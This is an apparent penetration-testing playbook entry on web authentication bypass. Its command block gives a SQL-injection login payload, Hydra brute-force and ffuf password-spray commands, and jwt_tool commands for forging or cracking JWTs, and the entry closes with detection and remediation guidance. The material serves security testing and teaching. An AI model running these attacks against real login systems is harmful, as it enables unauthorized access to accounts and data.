---
id: WEB-AUTHBYPASS
title: "Authentication Bypass"
category: web-application
attack: ["T1190", "T1110"]
platforms: ["web"]
tags: ["auth-bypass", "jwt", "brute-force", "session"]
tools: ["hydra", "jwt_tool", "ffuf"]
risk: medium
---
# Authentication Bypass

> **ATT&CK:** T1190, T1110 · **Category:** Web Application (VAPT) · **Platforms:** web · **OPSEC risk:** medium

## Overview

Authentication bypass covers flaws that let an attacker act as an authenticated or higher-privilege user without valid credentials - SQLi in the login query, JWT algorithm confusion or weak signing secrets, forced browsing to post-auth pages, response/status manipulation, and brute-force/password-spray against weak credential policies. It is a staple of VAPT because successful bypass usually grants direct access to sensitive functionality.

## Commands

```bash
# SQLi auth bypass in the username field when the login query is unparameterized.
' OR 1=1-- -
# Credential brute force; the trailing string is the failure marker Hydra matches on.
hydra -l <USER> -P <WORDLIST> <TARGET> http-post-form "/login:user=^USER^&pass=^PASS^:Invalid credentials"
# Forge a token using the alg:none / null-signature attack against servers that don't pin the algorithm.
python3 jwt_tool.py <JWT> -X a
# Crack a weak HMAC (HS256) signing secret offline from a captured token.
python3 jwt_tool.py <JWT> -C -d <WORDLIST>
# RS256-to-HS256 key-confusion: re-sign the token with the server's public key as the HMAC secret.
python3 jwt_tool.py <JWT> -X k -pk public.pem
# Rate-limited password spray/guess; -fr hides the failure response.
ffuf -u "https://<TARGET>/login" -w <PASS_WORDLIST> -X POST -d "user=<USER>&pass=FUZZ" -H 'Content-Type: application/x-www-form-urlencoded' -fr "invalid" -rate 10
```

## Detection & OPSEC

Brute force and spraying are loud - authentication logs fill with 401/403 failures, SIEM failed-login rules fire, and account-lockout/throttling trips; distributed or single-IP spraying is easily correlated. WAFs flag SQLi-style payloads in login parameters. JWT tampering, by contrast, is nearly silent server-side unless signature-validation failures are logged - accepting a forged token leaves only a normal-looking authenticated session, so instrument signature/alg-mismatch rejections. Successful bypass often shows as a session originating from an unusual IP/geo/device or skipping the expected login event entirely.

## Remediation

Parameterize the login query. For JWTs, pin the expected algorithm server-side (reject none and unexpected algs), use strong asymmetric keys or high-entropy HMAC secrets, validate exp/nbf/aud/iss, and prefer short-lived tokens with server-side revocation. Enforce MFA, rate limiting, exponential backoff, and lockout/CAPTCHA on authentication; use generic 'invalid credentials' errors. Ban default/weak passwords (screen against breach corpora), manage sessions securely (rotate on privilege change, HttpOnly/Secure cookies), and alert on anomalous logins and signature-validation failures.

## References

- https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html
- https://portswigger.net/web-security/authentication
- https://github.com/ticarpi/jwt_tool

